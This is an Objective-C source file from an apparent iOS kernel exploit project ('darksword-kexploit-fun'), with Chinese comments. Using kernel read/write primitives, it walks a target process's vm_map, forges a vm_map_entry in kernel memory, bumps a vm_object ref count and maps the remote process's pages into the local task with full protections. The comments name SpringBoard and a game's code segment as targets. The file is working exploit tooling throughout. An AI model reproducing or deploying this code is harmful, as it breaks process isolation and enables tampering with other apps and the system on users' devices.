//
//  vm.m
//  darksword-kexploit-fun
//
//  Created by seo on 3/29/26.
//

#import <Foundation/Foundation.h>
#include <stdlib.h>
#import "RemoteCall.h"
#import "vm.h"
#import "../kexploit/krw.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kutils.h"
#import "../kexploit/kexploit_opa334.h"

#define VM_PAGE_PACKED_PTR_BITS                         31
#define VM_PAGE_PACKED_PTR_SHIFT                        6
#define VM_KERNEL_POINTER_SIGNIFICANT_BITS              38
#define PAGE_MASK_K         (PAGE_SIZE - 1ULL)

extern kern_return_t mach_vm_allocate(task_t task, mach_vm_address_t *addr, mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t addr, mach_vm_size_t size);
extern kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

uint64_t vm_map_get_header(uint64_t vm_map_ptr)
{
    return vm_map_ptr + off_vm_map_hdr;
}

uint64_t vm_map_header_get_first_entry(uint64_t vm_header_ptr)
{
    return kread_ptr(vm_header_ptr + off_vm_map_header_links_next);
}

uint64_t vm_map_entry_get_next_entry(uint64_t vm_entry_ptr)
{
    return kread_ptr(vm_entry_ptr + off_vm_map_entry_links_next);
}

uint32_t vm_header_get_nentries(uint64_t vm_header_ptr)
{
    return kread32(vm_header_ptr + off_vm_map_header_nentries);
}

void vm_entry_get_range(uint64_t vm_entry_ptr, uint64_t *start_address_out, uint64_t *end_address_out)
{
    uint64_t range[2];
    kreadbuf(vm_entry_ptr + 0x10, &range[0], sizeof(range));
    if (start_address_out) *start_address_out = range[0];
    if (end_address_out) *end_address_out = range[1];
}

void vm_map_iterate_entries(uint64_t vm_map_ptr, void (^itBlock)(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop))
{
    uint64_t header = vm_map_get_header(vm_map_ptr);
    uint64_t entry = vm_map_header_get_first_entry(header);
    uint64_t numEntries = vm_header_get_nentries(header);

    while (entry != 0 && numEntries > 0) {
        uint64_t start = 0, end = 0;
        vm_entry_get_range(entry, &start, &end);

        BOOL stop = NO;
        itBlock(start, end, entry, &stop);
        if (stop) break;

        entry = vm_map_entry_get_next_entry(entry);
        numEntries--;
    }
}

// 旧的线性遍历：保留作树遍历失败时的兜底
static uint64_t vm_map_find_entry_linear(uint64_t vm_map_ptr, uint64_t address)
{
    __block uint64_t found_entry = 0;
    vm_map_iterate_entries(vm_map_ptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address >= start && address < end) {
            found_entry = entry;
            *stop = YES;
        }
    });
    return found_entry;
}

// 每张 vm_map 的「区间 -> entry」缓存：扫一次建好，查询走二分，
// 避免每次读页都从第一个 entry 线性扫一遍（目标 vm_map 大时会把扫描拖死）
#define VM_CACHE_MAX 65536
static uint64_t g_vc_map = 0;
static int      g_vc_n = 0;
static int      g_vc_sorted = 0;
static uint64_t *g_vc_s = NULL;
static uint64_t *g_vc_e = NULL;
static uint64_t *g_vc_ent = NULL;

static void vm_map_cache_clear(void) {
    free(g_vc_s); free(g_vc_e); free(g_vc_ent);
    g_vc_s = g_vc_e = g_vc_ent = NULL;
    g_vc_map = 0; g_vc_n = 0; g_vc_sorted = 0;
}

static void vm_map_cache_build(uint64_t vm_map_ptr) {
    vm_map_cache_clear();
    if (!vm_map_ptr) return;
    g_vc_s = malloc(sizeof(uint64_t) * VM_CACHE_MAX);
    g_vc_e = malloc(sizeof(uint64_t) * VM_CACHE_MAX);
    g_vc_ent = malloc(sizeof(uint64_t) * VM_CACHE_MAX);
    if (!g_vc_s || !g_vc_e || !g_vc_ent) { vm_map_cache_clear(); return; }
    __block int n = 0;
    __block int overflow = 0;
    vm_map_iterate_entries(vm_map_ptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (n >= VM_CACHE_MAX) { overflow = 1; *stop = YES; return; }
        g_vc_s[n] = start; g_vc_e[n] = end; g_vc_ent[n] = entry; n++;
    });
    if (overflow) {
        // 太大就用不了缓存，记下 map 防止每次都重建，查询改走线性
        free(g_vc_s); free(g_vc_e); free(g_vc_ent);
        g_vc_s = g_vc_e = g_vc_ent = NULL;
        g_vc_n = 0; g_vc_sorted = 0; g_vc_map = vm_map_ptr;
        return;
    }
    int sorted = 1;
    for (int i = 1; i < n; i++) if (g_vc_s[i] < g_vc_s[i-1]) { sorted = 0; break; }
    g_vc_map = vm_map_ptr; g_vc_n = n; g_vc_sorted = sorted;
}

static uint64_t vm_map_find_entry_cached(uint64_t vm_map_ptr, uint64_t address) {
    if (g_vc_map != vm_map_ptr) vm_map_cache_build(vm_map_ptr);
    if (g_vc_n <= 0 || !g_vc_sorted) return 0;
    int lo = 0, hi = g_vc_n - 1;
    while (lo <= hi) {
        int mid = lo + (hi - lo) / 2;
        if (address < g_vc_s[mid]) hi = mid - 1;
        else if (address >= g_vc_e[mid]) lo = mid + 1;
        else return g_vc_ent[mid];
    }
    return 0;
}

int vm_map_cache_count(void) { return g_vc_n; }

// 照 YH 的 _vm_map_find_entry（0x10010a1d0）：
//   root = kreadptr(vm_map + 0x38)；节点里 left = [node+0]、right = [node+8]
//   entry 相对 node 偏移 -0x20，start/end 在 node-0x10 / node-0x8
//   走到 start <= addr < end 就返回 entry
uint64_t vm_map_find_entry(uint64_t vm_map_ptr, uint64_t address)
{
    if (!vm_map_ptr || !address) return 0;
    // 线性遍历在 17.6.1 上验证过能稳定读 SpringBoard；
    // 树遍历（vm_map+0x38）返回过非法 entry，会让后续 kwrite_zone_element 写坏内核把 App 顶掉。
    // 先走区间缓存（一次建表、二分查询），缓存不可用时才退回线性。
    if (g_vc_map != vm_map_ptr) vm_map_cache_build(vm_map_ptr);
    if (g_vc_n > 0 && g_vc_sorted) {
        uint64_t ent = vm_map_find_entry_cached(vm_map_ptr, address);
        return ent;   // 缓存覆盖整张 map：0 就是没映射
    }
    return vm_map_find_entry_linear(vm_map_ptr, address);
}

bool VM_PACKING_IS_BASE_RELATIVE(struct VmPackingParams *p)
{
    return (p->vmpp_bits + p->vmpp_shift) <= VM_KERNEL_POINTER_SIGNIFICANT_BITS;
}

uint64_t vm_unpack_pointer(uint64_t packed, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        int64_t addr = (int64_t)packed;
        addr <<= (64 - params->vmpp_bits);
        addr >>= (64 - params->vmpp_bits - params->vmpp_shift);
        return (uint64_t)addr;
    }
    if (packed)
    {
        return (packed << params->vmpp_shift) + params->vmpp_base;
    }
    return 0;
}

uint64_t vm_pack_pointer(uint64_t ptr, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        return ptr >> params->vmpp_shift;
    }
    if (ptr)
    {
        return (ptr - params->vmpp_base) >> params->vmpp_shift;
    }
    return 0;
}

uint64_t VME_OFFSET(uint64_t vme_offset_raw)
{
    return vme_offset_raw << 12;
}

struct VMObject vm_get_object(uint64_t map, uint64_t address)
{
    struct VMObject result = {0};
 
    uint64_t entryAddr = vm_map_find_entry(map, address);
    if (!entryAddr) {
        if (g_RC_verbose)
            printf("[%s:%d] vm_map_find_entry failed\n", __FUNCTION__, __LINE__);
        return result;
    }
 
    struct vm_map_entry entry = {0};
    kreadbuf(entryAddr, &entry, sizeof(struct vm_map_entry));

    // submap 条目的 union 里不是压缩对象指针，解出来是垃圾地址，直接跳过
    uint64_t raw_union = 0;
    kreadbuf(entryAddr + 0x38, &raw_union, 8);
    if (raw_union & 2ULL) return result;
 
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
 
    uint32_t vme_object = entry.vme_object_or_delta;
    uint64_t vmeObject = vm_unpack_pointer((uint64_t)vme_object, &params);
    if (!is_kaddr_valid(vmeObject)) {
        if (g_RC_verbose)
            printf("[%s:%d] unpacked obj 0x%llx invalid (raw=%#x entry=0x%llx)\n",
                   __FUNCTION__, __LINE__, (unsigned long long)vmeObject,
                   vme_object, (unsigned long long)entryAddr);
        return result;
    }
 
    uint64_t vme_offset_raw = entry.vme_offset;
    uint64_t objectOffs = VME_OFFSET(vme_offset_raw);
 
    uint64_t entryOffs = address - entry.links.start + objectOffs;
 
    result.vmAddress    = address;
    result.address      = vmeObject;
    result.objectOffset = objectOffs;
    result.entryOffset  = entryOffs;
 
    return result;
}
 

struct VMShmem vm_create_shmem_with_object(struct VMObject *object)
{
    struct VMShmem shmem = {0};
    
    // 必须按整个 vm_object 的大小建 memory entry，mach_vm_map 的 offset 才能定位到目标页。
    // 之前改成只分配 1 页 + mach_vm_map offset=0，结果读哪个地址都返回对象第 0 页。
    uint64_t objSize = kread64(object->address + off_vm_object_vo_un1_vou_size);
    objSize = mach_vm_round_page(objSize);
    if (objSize < PAGE_SIZE) objSize = PAGE_SIZE;
    uint64_t roundedSize = objSize;
 
    mach_vm_address_t localAddr = 0;
    kern_return_t ret = mach_vm_allocate(mach_task_self_, &localAddr, roundedSize, VM_FLAGS_ANYWHERE);
    if (ret != KERN_SUCCESS) {
        if (g_RC_verbose)
            printf("[%s:%d] mach_vm_allocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        return shmem;
    }
 
    mach_port_t memoryObject = MACH_PORT_NULL;
    memory_object_size_t entrySize = roundedSize;
    ret = mach_make_memory_entry_64(mach_task_self_, &entrySize, (memory_object_offset_t)localAddr, VM_PROT_READ | VM_PROT_WRITE, &memoryObject, MACH_PORT_NULL);
    if (ret != KERN_SUCCESS) {
        if (g_RC_verbose)
            printf("[%s:%d] mach_make_memory_entry_64 failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    uint64_t shmemNamedEntry = task_get_ipc_port_kobject(task_self(), memoryObject);
    if (!is_kaddr_valid(shmemNamedEntry)) {
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    uint64_t shmemVMCopyAddr = kread64(shmemNamedEntry + off_vm_named_entry_backing_copy);
    if (!is_kaddr_valid(shmemVMCopyAddr)) {
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    uint64_t nextAddr        = kread64(shmemVMCopyAddr + off_vm_named_entry_size);
 
    // nextAddr 是内核地址，写之前先校验，免得写花内核结构（App 会当场消失）
    struct vm_map_entry entry = {0};
    if (!is_kaddr_valid(nextAddr) || (nextAddr & 7)) {
        printf("[%s:%d] nextAddr 非法 0x%llx (ne=0x%llx back=0x%llx)\n",
               __FUNCTION__, __LINE__, (unsigned long long)nextAddr,
               (unsigned long long)shmemNamedEntry, (unsigned long long)shmemVMCopyAddr);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    kreadbuf(nextAddr, &entry, sizeof(struct vm_map_entry));

    if (g_RC_verbose)
        printf("[%s:%d] entry 0x%llx obj=0x%x submap=%d kernobj=%d prot=0x%x\n",
               __FUNCTION__, __LINE__, (unsigned long long)nextAddr,
               entry.vme_object_or_delta, entry.is_sub_map, entry.vme_kernel_object,
               (unsigned)entry.protection);

    if (entry.vme_kernel_object || entry.is_sub_map) {
        printf("[%s:%d] Entry cannot be a submap or kernel object\n", __FUNCTION__, __LINE__);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
    uint64_t packedPointer = vm_pack_pointer(object->address, &params);
 
    if (!is_kaddr_valid(object->address)) {
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    uint32_t refCount = kread32(object->address + off_vm_object_ref_count);
    refCount++;
    kwrite32(object->address + off_vm_object_ref_count, refCount);
    
    entry.vme_object_or_delta = (uint32_t)packedPointer;
    // vme_offset 存的是 object 内的页号；这里要的是目标页在 object 里的页号
    // 照上游 darksword 的写法：vme_offset 写 objectOffs（字节），页内定位靠下面 mach_vm_map 的 offset
    entry.vme_offset = object->objectOffset;
 
    kwrite_zone_element(nextAddr, &entry, sizeof(struct vm_map_entry));
 
    mach_vm_address_t mappedAddr = 0;
    vm_prot_t curProt = VM_PROT_ALL | VM_PROT_IS_MASK;
    vm_prot_t maxProt = VM_PROT_ALL | VM_PROT_IS_MASK;
 
    ret = mach_vm_map(mach_task_self_, &mappedAddr, PAGE_SIZE, 0,
                       VM_FLAGS_ANYWHERE, memoryObject,
                       (memory_object_offset_t)object->entryOffset,
                       FALSE, curProt, maxProt, VM_INHERIT_NONE);
    if (ret != KERN_SUCCESS) {
        if (g_RC_verbose)
            printf("[%s:%d] mach_vm_map failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mappedAddr = 0;
    }
 
    ret = mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
    if (ret != KERN_SUCCESS)
        printf("[%s:%d] mach_vm_deallocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
 
    shmem.port          = (uint64_t)memoryObject;
    shmem.remoteAddress = object->vmAddress;
    shmem.localAddress  = (uint64_t)mappedAddr;
    shmem.used          = (mappedAddr != 0);
 
    return shmem;
}

struct VMShmem vm_map_remote_page(uint64_t vmMap, uint64_t address)
{
    struct VMShmem shmem = {0};
    struct VMObject vmObject = vm_get_object(vmMap, address);
    if (!vmObject.address)
    {
        if (g_RC_verbose)
            printf("[%s:%d] Failed to get VM object for 0x%llx\n", __FUNCTION__, __LINE__, (unsigned long long)address);
        return shmem;
    }

    // vm_create_shmem_with_object 按整个 vm_object 大小分配本地内存；
    // 落在巨型对象（大堆/共享缓存）里时等于一次几百 MB 的分配，App 会被 Jetsam 杀掉。
    if (!is_kaddr_valid(vmObject.address)) {
        if (g_RC_verbose)
            printf("[%s:%d] vmObject.address 0x%llx invalid\n", __FUNCTION__, __LINE__,
                   (unsigned long long)vmObject.address);
        return shmem;
    }
    uint64_t osize = kread64(vmObject.address + off_vm_object_vo_un1_vou_size);
    // 分配已经改成单页（见 vm_create_shmem_with_object 注释），
    // 这里不再按整个 object 大小做上限，否则游戏几百 MB 的 __TEXT 会被挡掉
    if (osize == 0) {
        return shmem;
    }

    return vm_create_shmem_with_object(&vmObject);
}
